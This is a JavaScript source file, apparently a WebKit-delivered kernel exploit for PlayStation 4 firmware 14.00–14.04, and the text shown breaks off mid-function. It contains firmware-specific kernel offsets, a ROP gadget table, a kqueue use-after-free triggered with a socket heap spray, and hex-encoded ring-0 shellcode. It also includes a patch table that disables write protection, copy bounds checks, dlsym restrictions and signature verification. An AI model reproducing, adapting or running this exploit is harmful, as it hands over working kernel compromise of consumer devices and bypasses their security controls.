/*
    afterglow -- PlayStation 4 kernel exploit for firmware 14.00
    Port to the raw13 host (WebKit entry), from the Lua original.

    Copyright (C) 2026 well0nez

    This program is free software: you can redistribute it and/or modify
    it under the terms of the GNU Affero General Public License as
    published by the Free Software Foundation, either version 3 of the
    License, or (at your option) any later version.

    This program is distributed in the hope that it will be useful,
    but WITHOUT ANY WARRANTY; without even the implied warranty of
    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
    GNU Affero General Public License for more details.

    You should have received a copy of the GNU Affero General Public License
    along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

import { int64 } from "./int64.js";

const S = {
  read: 3, open: 5, close: 6, ioctl: 54, mprotect: 74, socket: 97, setsockopt: 105,
  getuid: 24, kqueue: 362, kevent: 363, mmap: 477, lseek: 478, thr_self: 432,
  getpid: 20, pipe: 42, pipe2: 542, sysctl: 202, socketpair: 135, dup: 41,
  cpuset_getaffinity: 487, cpuset_setaffinity: 488,
  dynlib_get_list: 592, dynlib_get_info: 593,
};

/* offsets into the kernel image, firmware 14.00 / 14.02 / 14.04 */
const K = {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a80f68,
  prison0:   0x111fa18,
  rootvnode: 0x2136e90,
};

/* offsets for firmware 14.04 — VERIFIED from afterglow-web FIRMWARE["14.04"].
 * swap_rbp: 4e 95 c3 — the only REX.WRX match in .text. Re-checked directly in
 *   records-safety\kernel_1404.bin: 4e95c3 sits at 0x0a81418; the old 0x0a81478
 *   was the 14.02 value and holds 61 7f f1 95 ... in the 14.04 image.
 * padding/ghKmem: from afterglow-web, zero-transition + func@466890 identical. */
const K_1404 = {
  anchor:    0x00e6c30,
  swap_rbp:  0x0a81418,  // [rva 0x0a81418 | 14.04 | dump-verified 4e95c3]
  prison0:   0x0111fa18,
  rootvnode: 0x02136e90,
  padding:   0x0b3a258,
  ghKmem:    0x0466920,
};

// module-level fw flag; set by attempt() before any loadPayload call
let _is1404 = false;
let _kqDevice = null;   // path of a device with kqfilter support (found by scan)

/* offsets into libSceLibcInternal, with the bytes that must be found there */
const GADGETS = {
  pivot:  [0x0d2812, "488b67385fc3"],
  rdi:    [0x0a6bae, "5fc3"],
  rsi:    [0x095560, "5ec3"],
  rdx:    [0x04e6d2, "5ac3"],
  rcx:    [0x0943ee, "59c3"],
  store:  [0x041ceb, "488907c3"],
  load:   [0x0120b1, "488b07c3"],
  load8:  [0x057fae, "488b4008c3"],
  add:    [0x0aaf8b, "4801f8c3"],
  sub:    [0x0275b4, "4829f8c3"],
  shr:    [0x0a9ba2, "48d3e8c3"],
  shl:    [0x0a9b98, "48d3e0c3"],
  memcpy: [0x026ad0, "554889e54889f8"],
  leave:  [0x09e59d, "c9c3"],
};

const HOST = { page: 0x130000, free: 0x130730, last: 0x131000 };

const TUNE = {
  // Aligned with the verified 14.04 reference (afterglow-web FIRMWARE["14.04"]).
  // sprays 126: "a hard floor, one short of it never lands" in the 128-byte zone.
  // object 104: falls into the 128-byte malloc zone; a request of 128 rounds up
  //   to 256 (header included) and lands in the wrong bucket, so the freed
  //   object is never reclaimed.
  sprays: 126,
  object: 104,
  window: 0x4000,
  entries: 420,
  // 0x90, not 0x80: the map walk below reads fields at +0x5c and +0x88 of each
  // entry, so an 0x80 stride would read the next entry. Verified 14.04 reference
  // (afterglow-web TUNE) uses 0x90.
  stride: 0x90,
  seed: 45,
  spare: 8,
  units: 15,
  batch: 60,
  ceiling: 80,
};

const PROBE_NODES = ["/dev/rng", "/dev/urandom", "/dev/random", "/dev/zero", "/dev/null"];

/* BOOTSTRAP carries kernel addresses inside its machine code — firmware-specific.
 * The only difference between 14.00/14.02 and 14.04 is two embedded offsets
 * (0x1faada→0x1fb2da, 0x1faadd→0x1fb2dd) which correspond to sysent slots. */
const BOOTSTRAP_1402 =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681daaa1f0037c681ddaa1f00370f"
  + "20c0480d000001000f22c031c0c3";
const BOOTSTRAP_1404 =
    "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff"
  + "0f22c0c781900400000000000066c781b5040000eb0066c781b9040000eb00c6"
  + "81c2040000eb66c781b40a0000ff26488d91b40a0000c781802d100102000000"
  + "488991882d1001c781ac2d100101000000c681dab21f0037c681ddb21f00370f"
  + "20c0480d000001000f22c031c0c3";
let BOOTSTRAP = BOOTSTRAP_1402;

/* HEN hook-site beacon — read these after the HEN thread starts to confirm
 * HEN's own kernel patches are live. Each entry: { rva, orig, label }.
 * "orig" = the original call instruction to sceSblPfsSetKeys (5 bytes LE).
 * If the bytes at kbase+rva differ from "orig", HEN has hooked the site.
 *
 * 14.02: hook sites 0x06a39f9 / 0x06a3c2a → call 0x0627270
 * 14.04: hook sites 0x006a3e39 / 0x006a406a → call 0x006276b0
 *
 * Displacement check:
 *   hook1_14.02: 0x0627270-(0x06a39f9+5) = -0x7c78e  → e8 72 38 f8 ff
 *   hook2_14.02: 0x0627270-(0x06a3c2a+5) = -0x1cbbf  → e8 41 34 fe ff
 *   hook1_14.04: 0x006276b0-(0x006a3e39+5) = -0x7c78e → e8 72 38 f8 ff (same)
 *   hook2_14.04: 0x006276b0-(0x006a406a+5) = -0x1c9bf → e8 41 36 fe ff */
const HEN_HOOK_SITES = {
  "14.02": [
    { rva: 0x06a39f9, orig: [0xe8, 0x72, 0x38, 0xf8, 0xff], label: "mountpfs_hook1" },
    { rva: 0x06a3c2a, orig: [0xe8, 0x41, 0x34, 0xfe, 0xff], label: "mountpfs_hook2" },
  ],
  "14.04": [
    { rva: 0x6a3e39, orig: [0xe8, 0x72, 0x38, 0xf8, 0xff], label: "mountpfs_hook1" },
    { rva: 0x6a406a, orig: [0xe8, 0x41, 0x36, 0xfe, 0xff], label: "mountpfs_hook2" },
  ],
};

/* verifyHenHooks — called ~4s after the HEN thread starts.
 * Reads each hook site via the kernel interface (still live after teardown).
 * Logs one line per site: "ORIG" (HEN not yet hooked), "HOOKED" (HEN active),
 * "UNCHANGED" (same as original — HEN has not run yet or failed), or
 * "UNREADABLE" (k.read failed). Reports an overall PASS or FAIL. */
function verifyHenHooks(k, kbase, is1404) {
  const fwKey = is1404 ? "14.04" : "14.02";
  const sites = HEN_HOOK_SITES[fwKey];
  if (!sites) { say("[hen-beacon] no hook table for fw " + fwKey); return; }
  let hooked = 0, unchanged = 0, unreadable = 0;
  for (let i = 0; i < sites.length; i++) {
    const s = sites[i];
    const addr = plus(kbase, s.rva);
    let cur = null;
    try { cur = k.read(addr, 5); } catch (e) { cur = null; }
    if (!cur) {
      say("[hen-beacon] " + s.label + " @ 0x" + s.rva.toString(16) + " UNREADABLE");
      unreadable++;
      continue;
    }
    const isOrig = cur[0] === s.orig[0] && cur[1] === s.orig[1] &&
                   cur[2] === s.orig[2] && cur[3] === s.orig[3] && cur[4] === s.orig[4];
    const got = Array.from(cur).map(function(b) { return b.toString(16).padStart(2,"0"); }).join("");
    if (isOrig) {
      say("[hen-beacon] " + s.label + " @ 0x" + s.rva.toString(16) + " UNCHANGED (orig=" + got + ") -- HEN hook not installed");
      unchanged++;
    } else {
      say("[hen-beacon] " + s.label + " @ 0x" + s.rva.toString(16) + " HOOKED (got=" + got + ") -- HEN active at this site");
      hooked++;
    }
  }
  if (hooked === sites.length) {
    say("[hen-beacon] ALL " + hooked + "/" + sites.length + " HEN hook sites confirmed ACTIVE on " + fwKey + " -- HEN INITIALIZED");
  } else if (hooked > 0) {
    say("[hen-beacon] PARTIAL: " + hooked + "/" + sites.length + " sites hooked -- HEN may still be initializing");
  } else if (unreadable === sites.length) {
    say("[hen-beacon] kernel interface gone -- cannot verify HEN hooks (reboot if handles were lost)");
  } else {
    say("[hen-beacon] 0/" + sites.length + " HEN hook sites changed -- HEN DID NOT INITIALIZE on " + fwKey);
  }
}

/* Patch table: offsets from afterglow-web PATCH_TABLE["14.04"] (VERIFIED).
 * Entry [3] is the ORIGINAL byte at that offset — guards against wrong kernel.
 * 16 sites: 10 copy-bypass + 4 dlsym/load_prx + 2 safety.
 * word-zero (0x02bdb93) and copyout (0x02be3ad) are new in 14.04.
 * dlsym offsets differ from 14.02: JNE near encoding (90e9) at different addrs. */
const PATCHES = [
  [0x0000acd, "eb",       "bcopy",                           "76"],
  [0x02bda0d, "eb",       "bzero",                           "76"],
  [0x02bda51, "eb",       "pagezero",                        "76"],
  [0x02bdacd, "eb",       "memcpy",                          "76"],
  [0x02bdb11, "eb",       "pagecopy",                        "76"],
  [0x02bdb93, "eb",       "word-zero (new in 14.04)",        "76"],
  [0x02bdcbd, "eb",       "copyin",                          "76"],
  [0x02be16d, "eb",       "copyinstr",                       "76"],
  [0x02be23d, "eb",       "copystr",                         "76"],
  [0x02be3ad, "eb",       "copyout (new in 14.04)",          "76"],
  [0x01b7c62, "90e9",     "dlsym, first check (JNE near)",   "0f85"],
  [0x01b7c70, "90e9",     "dlsym, second check (JNE near)",  "0f85"],
  [0x01b7694, "90e9",     "load_prx (JE, validates 0x3b35c0)", "0f84"],
  [0x01b7caf, "90e90000", "dlsym, open it to every caller",  "0f85"],
  [0x0628ac4, "eb00",     "self verification",               "7407"],
  [0x06293af, "eb00",     "delayed panic on suspend",        "7541"],
];

const STATE = { ctx: null, units: {}, clones: 0, base: null, stubs: {}, batch: undefined, retry: false };

function host() {
  if (!STATE.ctx) throw new Error("afterglow: no host installed");
  return STATE.ctx;
}

function say(fmt) {
  host().mark("AG", fmt);
  try {
    // Log straight to whatever host served this page (relative), so the
    // address is never stale. keepalive lets a trailing line survive a
    // WebProcess teardown better than a normal fetch.
    fetch("/ag_log?m=" + encodeURIComponent(fmt), { keepalive: true }).catch(function () {});
  } catch (e) {}
}

const LOW = 0x100000000;

function v(low, hi) { return new int64(low >>> 0, (hi || 0) >>> 0); }
function plus(a, n) { return n < 0 ? a.sub32(-n) : a.add32(n); }
function same(a, b) { return !!b && a.low === b.low && a.hi === b.hi; }
function inText(a) { return a.hi >= 0xffffff00 && a.low !== 0; }
function inHeap(a) { return a.hi >= 0xffff0000 && a.hi < 0xffffff00 && a.low !== 0; }
function text(a) { return "0x" + a.toString(16).padStart(16, "0"); }

function seedStubs() {
  const c = host();
  const need = new Set();
  for (const k in S) {
    const n = S[k];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
  }
  if (!need.size) return [];

  const base = c.libkernelBase;
  if (!base) return Array.from(need);

  const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
  for (let o = 0; o < limit && need.size; o += 16) {
    const q = c.p.read8(base.add32(o));
    if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
    const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
    if (!need.has(n)) continue;
    STATE.stubs[n] = base.add32(o);
    need.delete(n);
  }
  return Array.from(need);
}

function stubFor(num) {
  const c = host();
  if (STATE.stubs[num]) return STATE.stubs[num];
  if (c.stubAddr && c.stubAddr.has(num)) return c.stubAddr.get(num);
  return null;
}

function sc(num) {
  const a = Array.prototype.slice.call(arguments, 1);
  const t = stubFor(num);
  if (!t) throw new Error("afterglow: no libkernel stub for syscall " + num);
  return host().callAddr(t, a);
}

function alloc(size) {
  const c = host();
  const ab = new ArrayBuffer(size);
  const u8 = new Uint8Array(ab);
  const dv = new DataView(ab);
  c.keepAlive.push(ab, u8, dv);
  return { ab: ab, u8: u8, dv: dv, at: c.bufAddr(ab) };
}

function rd4(at) { return host().p.read4(at) >>> 0; }
function rd8(at) { const r = host().p.read8(at); return v(r.low, r.hi); }
function wr1(at, b) { host().p.write1(at, b & 0xff); }
function wr4(at, n) { host().p.write4(at, n >>> 0); }
function wr8(at, q) { host().p.write8(at, q); }

function rdbuf(at, len) {
  const out = new Uint8Array(len);
  const pr = host().p;
  let i = 0;
  while (i + 8 <= len) {
    const q = pr.read8(plus(at, i));
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let k = 0; k < 4; k++) { out[i + k] = lo & 0xff; lo = lo >>> 8; }
    for (let k = 0; k < 4; k++) { out[i + 4 + k] = hi & 0xff; hi = hi >>> 8; }
    i += 8;
  }
  while (i < len) { out[i] = pr.read1(plus(at, i)) & 0xff; i++; }
  return out;
}

function wrbuf(at, bytes) {
  for (let i = 0; i < bytes.length; i++) wr1(plus(at, i), bytes[i]);
}

function unhex(s) {
  const out = new Uint8Array(s.length / 2);
  for (let i = 0; i < out.length; i++) out[i] = parseInt(s.substr(i * 2, 2), 16);
  return out;
}

function sameBytes(a, b) {
  if (a.length !== b.length) return false;
  for (let i = 0; i < a.length; i++) if (a[i] !== b[i]) return false;
  return true;
}

function pokeAt(buf, off, q) {
  buf.dv.setUint32(off, q.low >>> 0, true);
  buf.dv.setUint32(off + 4, q.hi >>> 0, true);
}

function wipe(buf, len) { buf.u8.fill(0, 0, len); }

function cstr(s) {
  const b = alloc(s.length + 8);
  for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i);
  b.u8[s.length] = 0;
  return b;
}

function splitNum(n) { return v(n % LOW, Math.floor(n / LOW)); }
function asQ(x) { return (typeof x === "number") ? splitNum(x) : x; }

function codeAt(pageAt, off) {
  return {
    at: plus(pageAt, off),
    n: 0,
    reset: function () { this.n = 0; return this; },
    byte: function (b) { wr1(plus(this.at, this.n), b); this.n++; return this; },
    hex: function (s) {
      const b = unhex(s);
      for (let i = 0; i < b.length; i++) this.byte(b[i]);
      return this;
    },
    dw: function (n) {
      for (let k = 0; k < 4; k++) this.byte(Math.floor(n / Math.pow(256, k)) % 256);
      return this;
    },
    qw: function (q) { return this.dw(q.low >>> 0).dw(q.hi >>> 0); },
    imm: function (bytes) {
      for (let i = 0; i < bytes.length; i++) this.byte(bytes[i]);
      return this;
    },
  };
}

function makeChain(buf, gad) {
  return {
    buf: buf, base: buf.at, n: 0, fix: [], g: gad,

    slot: function (q) { pokeAt(this.buf, this.n * 8, asQ(q)); this.n++; return this.n - 1; },
    num: function (n) { return this.slot(asQ(n)); },
    hole: function () { return this.slot(v(0, 0)); },
    where: function (i) { return plus(this.base, i * 8); },
    gad: function (name) { return this.slot(this.g[name]); },
    point: function (hole, target) { this.fix.push([hole, target]); },

    seal: function () {
      for (let i = 0; i < this.fix.length; i++) {
        pokeAt(this.buf, this.fix[i][0] * 8, this.where(this.fix[i][1]));
      }
      this.gad("leave");
    },

    rdi: function (n) { this.gad("rdi"); return this.num(n); },
    rsi: function (n) { this.gad("rsi"); return this.num(n); },
    rdx: function (n) { this.gad("rdx"); return this.num(n); },

    follow: function (off) {
      const d = off - 8;
      if (d >= 0) { this.rdi(d); this.gad("add"); } else { this.rdi(-d); this.gad("sub"); }
      this.gad("load8");
    },

    save_rax: function (at) { this.rdi(at); this.gad("store"); },
    load_rax: function (at) { this.rdi(at); this.gad("load"); },

    grab: function (dst, len) {
      this.gad("rdi"); const h = this.hole();
      this.gad("store");
      this.gad("rsi"); const s = this.hole();
      this.point(h, s);
      this.rdx(len); this.rdi(dst); this.gad("memcpy");
      return s;
    },

    put: function (dst, src, len) {
      this.gad("rdi"); this.slot(dst);
      this.rsi(src); this.rdx(len); this.gad("memcpy");
    },
  };
}

function shooter(gad) {
  const s = {
    g: gad, fired: 0, sprayed: 0, devs: [], queues: [],
    sockaddr: alloc(16),
  };
  const bs = [16, 2, 0x04, 0xD2, 0x0a, 0, 0, 1];
  for (let i = 0; i < bs.length; i++) s.sockaddr.u8[i] = bs[i];

  s.hold = function (path) {
    // try O_RDONLY first; some fw builds need O_RDWR (2) for the clone node
    let fd = sc(S.open, cstr(path).at, 0).i32;
    if (fd < 0 && path === "/dev/dipsw") fd = sc(S.open, cstr(path).at, 2).i32;
    if (fd >= 0) this.devs.push(fd);
    return fd;
  };

  s.take = function (build, room) {
    this.why = null;

    const unit = this.fired;
    STATE.units[unit] = true;
    this.fired++;

    // --- choose UAF path: device-based (original afterglow style) or pipe fallback ---
    const useDevice = !!_kqDevice;
    let watched = -1;
    let doomed = -1;
    let pipeR = -1, pipeW = -1, seedFd = -1;

    if (useDevice) {
      // DEVICE PATH (reference model): two opens of the same unit. The knote is
      // armed on `watched`; closing the *second* fd (`doomed`) frees the unit's
      // private data while the knote on `watched` still points at it. Closing
      // the same fd we armed (the old code) removes the knote with it.
      say("    [take] device path: " + _kqDevice);
      const devFd = sc(S.open, cstr(_kqDevice).at, 0).i32;
      if (devFd < 0) {
        this.why = "device open failed: " + _kqDevice + " errno=" + host().errno();
        return null;
      }
      const devFd2 = sc(S.open, cstr(_kqDevice).at, 0).i32;
      if (devFd2 < 0) {
        this.why = "second device open failed: " + _kqDevice + " errno=" + host().errno();
        sc(S.close, devFd);
        return null;
      }
      say("    [take] step 1: device watched=" + devFd + " doomed=" + devFd2);
      watched = devFd;
      doomed = devFd2;
      // don't push to devs — we close doomed explicitly below
    } else {
      // NO-DEVICE FALLBACK: try socket+dup first (may be unpatched on 14.04 if Sony only
      // fixed pipe-specific knote_fdclose path), then fall back to pipe+dup.
      say("    [take] no kqfilter device -- trying socket+dup UAF");
      const spBuf = alloc(8);
      const spRv = sc(S.socketpair, 1, 1, 0, spBuf.at).i32;
      if (spRv === 0) {
        const sp0 = spBuf.dv.getInt32(0, true);
        const sp1 = spBuf.dv.getInt32(4, true);
        this.devs.push(sp0);
        this.devs.push(sp1);
        const spDup = sc(S.dup, sp0).i32;
        if (spDup >= 0) {
          doomed = spDup;
          watched = spDup;
          seedFd = sp0;
          say("    [take] socket+dup: sp0=" + sp0 + " sp1=" + sp1 + " doomed=" + spDup);
        } else {
          say("    [take] socket dup failed errno=" + host().errno() + " -- falling to pipe");
        }
      } else {
        say("    [take] socketpair failed errno=" + host().errno() + " -- falling to pipe");
      }

      if (doomed < 0) {
        say("    [take] step 1: pipe() ...");
        const pipeBuf = alloc(8);
        const pipeRv = sc(S.pipe, pipeBuf.at).i32;
        if (pipeRv < 0) {
          this.why = "pipe failed errno=" + host().errno();
          return null;
        }
        pipeR = pipeBuf.dv.getInt32(0, true);
        pipeW = pipeBuf.dv.getInt32(4, true);
        say("    [take] step 1: pipe read=" + pipeR + " write=" + pipeW);
        this.devs.push(pipeR);
        this.devs.push(pipeW);
        say("    [take] step 2: dup read-end for doomed ...");
        doomed = sc(S.dup, pipeR).i32;
        say("    [take] step 2: doomed fd=" + doomed);
        if (doomed < 0) {
          this.why = "dup failed errno=" + host().errno();
          return null;
        }
        watched = doomed;
        seedFd = pipeR;
      }
    }

    say("    [take] step 3: kqueue ...");
    const q = sc(S.kqueue).i32;
    say("    [take] step 3: kqueue fd=" + q);
    if (q < 0) {
      this.why = "kqueue() failed errno=" + host().errno();
      return null;
    }
    this.queues.push(q);
    const ev = alloc(32);
    const arm = function () {
      ev.dv.setUint32(0, watched >>> 0, true);
      ev.dv.setUint32(4, 0, true);
      ev.dv.setUint16(8, 0xFFFF, true);
      ev.dv.setUint16(10, 0x0001, true);
      ev.dv.setUint32(12, 0, true);
      ev.u8.fill(0, 16, 32);
      return sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    };
    say("    [take] step 4: kevent arm ...");
    const armed = arm();
    say("    [take] step 4: armed rv=" + armed);
    if (armed !== 0) {
      this.why = "kevent would not arm, rv=" + armed
                 + " errno " + host().errno();
      return null;
    }
    say("    [take] all guards passed (" + (useDevice ? "device" : "pipe") + "), proceeding to spray");

    const rop = alloc(room || 0x400);
    const frame = alloc(0x100);
    wipe(frame, 0x100);
    const c = makeChain(rop, this.g);
    c.num(0);
    build(c);
    c.seal();
    pokeAt(frame, 0x38, rop.at);

    const body = alloc(TUNE.object);
    wipe(body, TUNE.object);
    pokeAt(body, 0x38, this.g.pivot);
    pokeAt(body, 0x58, frame.at);

    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    req.dv.setUint32(4, 0, true);
    pokeAt(req, 8, this.sockaddr.at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);

    // seed dups: only meaningful for pipe path (heap grooming around pipe knote)
    if (!useDevice) {
      const want = TUNE.seed;
      for (let i = 0; i < want; i++) {
        if (seedFd < 0) break;
        const d = sc(S.dup, seedFd).i32;
        if (d < 0) break;
        this.devs.push(d);
        STATE.clones++;
      }
    }

    const socks = [];
    for (let i = 0; i < TUNE.sprays; i++) {
      const fd = sc(S.socket, 2, 2, 0).i32;
      if (fd < 0) break;
      socks.push(fd);
    }

    const hh = host();
    const stub = stubFor(S.setsockopt);
    
    if (STATE.batch === undefined && hh.prepareMany && stub) {
      STATE.batch = 0;
      for (let n = TUNE.sprays; n >= 8; n = Math.floor(n * 3 / 4)) {
        try {
          const probeCalls = [];
          for (let i = 0; i < n; i++) probeCalls.push([stub, [0, 17, 128, req.at, 40]]);
          hh.prepareMany(probeCalls);
          STATE.batch = n; break;
        } catch (e) { }
      }
      say("    rop stack takes " + STATE.batch + " calls per entry");
    }
    const batch = (hh.prepareMany && hh.runPrepared && stub) ? (STATE.batch || 0) : 0;
    const fertig = [];
    if (batch) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      for (let i = 0; i < calls.length; i += batch) {
        fertig.push(hh.prepareMany(calls.slice(i, i + batch)));
      }
      hh.runPrepared(hh.prepareMany([[stubFor(S.getuid), []]]));
    }

    const t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    sc(S.close, doomed);
    if (batch) {
      for (let i = 0; i < fertig.length; i++) hh.runPrepared(fertig[i]);
    } else {
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
    }
    const t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
    this.window = t1 - t0;
    this.batched = batch;
    if (!useDevice) {
      for (let i = 0; i < TUNE.spare; i++) {
        if (seedFd >= 0) { const d = sc(S.dup, seedFd).i32; if (d >= 0) this.devs.push(d); }
      }
    }

    this.sprayed = socks.length;
    const r = arm();
    for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
    say("    window " + this.window.toFixed(2) + " ms for " + socks.length
        + " setsockopt in " + (this.batched ? fertig.length : socks.length) + " entries");
    return r;
  };

  return s;
}

function ran(r) { return r !== null && r === -1; }

function qAt(buf, off) {
  return v(buf.dv.getUint32(off, true), buf.dv.getUint32(off + 4, true));
}

const GATE = 0x0a0, BODY = 0x0c0, OUT = 0x400, FLAG = 0x420, STAGE = 0x440;
const STAGE_MAX = 0x400;
const SIGIL = 0x600D600D;

function openRing0(roomAt) {
  const r = { at: roomAt, body: codeAt(roomAt, BODY) };
  codeAt(roomAt, GATE).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");

  r.begin = function () { return this.body.reset(); };

  r.run = function () {
    this.body.hex("48b8").qw(plus(this.at, FLAG)).hex("c700").dw(SIGIL).hex("31c0").hex("c3");
    wr4(plus(this.at, FLAG), 0);
    host().callAddr(plus(this.at, GATE), [11, plus(this.at, BODY)]);
    return (rd4(plus(this.at, FLAG)) >>> 0) === (SIGIL >>> 0);
  };

  r.out = function () { return rd8(plus(this.at, OUT)); };

  r.thread = function () {
    this.begin().hex("48ba").qw(plus(this.at, OUT)).hex("48893a");
    return this.run() ? this.out() : null;
  };

  r.base = function () {
    const c = this.begin();
    c.hex("b9").dw(0xc0000082).hex("0f32");
    c.hex("48c1e220").hex("89c0").hex("4809c2");
    c.hex("48b8").qw(plus(this.at, OUT)).hex("488910");
    return this.run() ? plus(this.out(), -0x1c0) : null;
  };

  r.copy = function (dst, src, len, guarded) {
    const c = this.begin();
    if (guarded) c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    c.hex("48bf").qw(dst);
    c.hex("48be").qw(src);
    c.hex("48b9").qw(splitNum(len));
    c.hex("fc").hex("f3a4");
    if (guarded) c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.apply = function (base, list) {
    const c = this.begin();
    c.hex("48b9").qw(base);
    c.hex("0f20c0").hex("4825").dw(0xfffeffff).hex("0f22c0");
    for (let i = 0; i < list.length; i++) {
      const bytes = unhex(list[i][1]);
      if (bytes.length === 1) c.hex("c681");
      else if (bytes.length === 2) c.hex("66c781");
      else c.hex("c781");
      c.dw(list[i][0]).imm(bytes);
    }
    c.hex("0f20c0").hex("480d").dw(0x00010000).hex("0f22c0");
    return this.run();
  };

  r.read = function (at, len) {
    len = len || 8;
    if (!this.copy(plus(this.at, STAGE), at, len, false)) return null;
    return rdbuf(plus(this.at, STAGE), len);
  };

  r.read_v = function (at) {
    const s = this.read(at, 8);
    if (!s) return null;
    let lo = 0, hi = 0;
    for (let i = 3; i >= 0; i--) lo = lo * 256 + s[i];
    for (let i = 7; i >= 4; i--) hi = hi * 256 + s[i];
    return v(lo, hi);
  };

  r.write = function (at, bytes) {
    wrbuf(plus(this.at, STAGE), bytes);
    return this.copy(at, plus(this.at, STAGE), bytes.length, true);
  };

  r.write_v = function (at, q) {
    const b = new Uint8Array(8);
    let lo = q.low >>> 0, hi = q.hi >>> 0;
    for (let i = 0; i < 4; i++) { b[i] = lo % 256; lo = Math.floor(lo / 256); }
    for (let i = 4; i < 8; i++) { b[i] = hi % 256; hi = Math.floor(hi / 256); }
    return this.write(at, b);
  };

  return r;
}

function isZero(q) { return !q || ((q.low >>> 0) === 0 && (q.hi >>> 0) === 0); }

let MAPS = null;

function findLibByShape() {
  const r = { base: null, entries: 0, big: 0, first: [], note: null };
  MAPS = [];
  const pid = sc(S.getpid).i32;
  const mib = alloc(16);
  mib.dv.setInt32(0, 1, true); mib.dv.setInt32(4, 14, true);
  mib.dv.setInt32(8, 32, true); mib.dv.setInt32(12, pid, true);
  const len = alloc(8);
  len.dv.setUint32(0, 0, true); len.dv.setUint32(4, 0, true);
  let rv = sc(S.sysctl, mib.at, 4, 0, len.at, 0, 0).i32;
  let need = len.dv.getUint32(0, true);
  if (rv !== 0 || !need) { r.note = "vmmap sizing rv=" + rv; return r; }
  const buf = alloc(need + 0x8000);
  len.dv.setUint32(0, need + 0x8000, true); len.dv.setUint32(4, 0, true);
  rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
  if (rv !== 0 || !used) { r.note = "vmmap read rv=" + rv; return r; }

  const span = HOST.last;
  const cand = [];
  let off = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    r.entries++;
    const start = qAt(buf, off + 8), stop = qAt(buf, off + 16);
    MAPS.push([start, stop]);
    if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
    const bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
    if (start.hi > 0 && (start.low & 0x3fff) === 0 && bytes >= span) {
      cand.push(start); r.big++;
    }
    off += size;
  }

  const probes = [GADGETS.pivot, GADGETS.memcpy];
  for (let i = 0; i < cand.length; i++) {
    let all = true;
    for (let k = 0; k < probes.length && all; k++) {
      const want = unhex(probes[k][1]);
      if (!sameBytes(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
    }
    if (all) { r.base = cand[i]; return r; }
  }
  r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
  return r;
}

function findLib(name) {
  const r = { base: null, rv: null, count: 0, seen: [], note: null };
  const list = alloc(4 * 0x300), count = alloc(8);
  count.dv.setUint32(0, 0, true); count.dv.setUint32(4, 0, true);
  r.rv = sc(S.dynlib_get_list, list.at, 0x300, count.at).i32;
  r.count = count.dv.getUint32(0, true);
  if (r.rv !== 0) { r.note = "dynlib_get_list rv=" + r.rv; return r; }
  if (!r.count) { r.note = "the module list came back empty"; return r; }

  const info = alloc(0x160);
  for (let i = 0; i < r.count; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
    if (rv !== 0) continue;
    let nm = "";
    for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
    if (r.seen.length < 6) r.seen.push(nm);
    if (nm === name) {
      let b = qAt(info, 0x108);
      if (!isZero(b)) { r.base = b; r.at = "0x108"; return r; }
      const cand = [];
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const q = qAt(info, o);
        if (isZero(q)) continue;
        if (q.hi > 0x40) continue;
        if ((q.low & 0x3fff) !== 0) continue;
        cand.push("+0x" + o.toString(16) + "=" + text(q));
        if (r.base === null) { r.base = q; r.at = "+0x" + o.toString(16); }
      }
      r.note = cand.length
        ? ("base not at +0x108; grid aligned candidates: " + cand.join(" "))
        : "found " + name + " but no plausible base anywhere in the info struct";
      return r;
    }
  }
  r.note = name + " is not among the " + r.count + " modules";
  return r;
}

function pinCore() {
  const mask = alloc(16);
  mask.u8.fill(0);
  let rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
  if (rv !== 0) return { ok: false, note: "getaffinity rv=" + rv };

  let core = -1, allowed = [];
  for (let b = 0; b < 128; b++) {
    if ((mask.u8[b >> 3] >> (b & 7)) & 1) { if (core < 0) core = b; allowed.push(b); }
  }
  if (core < 0) return { ok: false, note: "no core in the mask" };

  mask.u8.fill(0);
  mask.u8[core >> 3] = 1 << (core & 7);
  rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
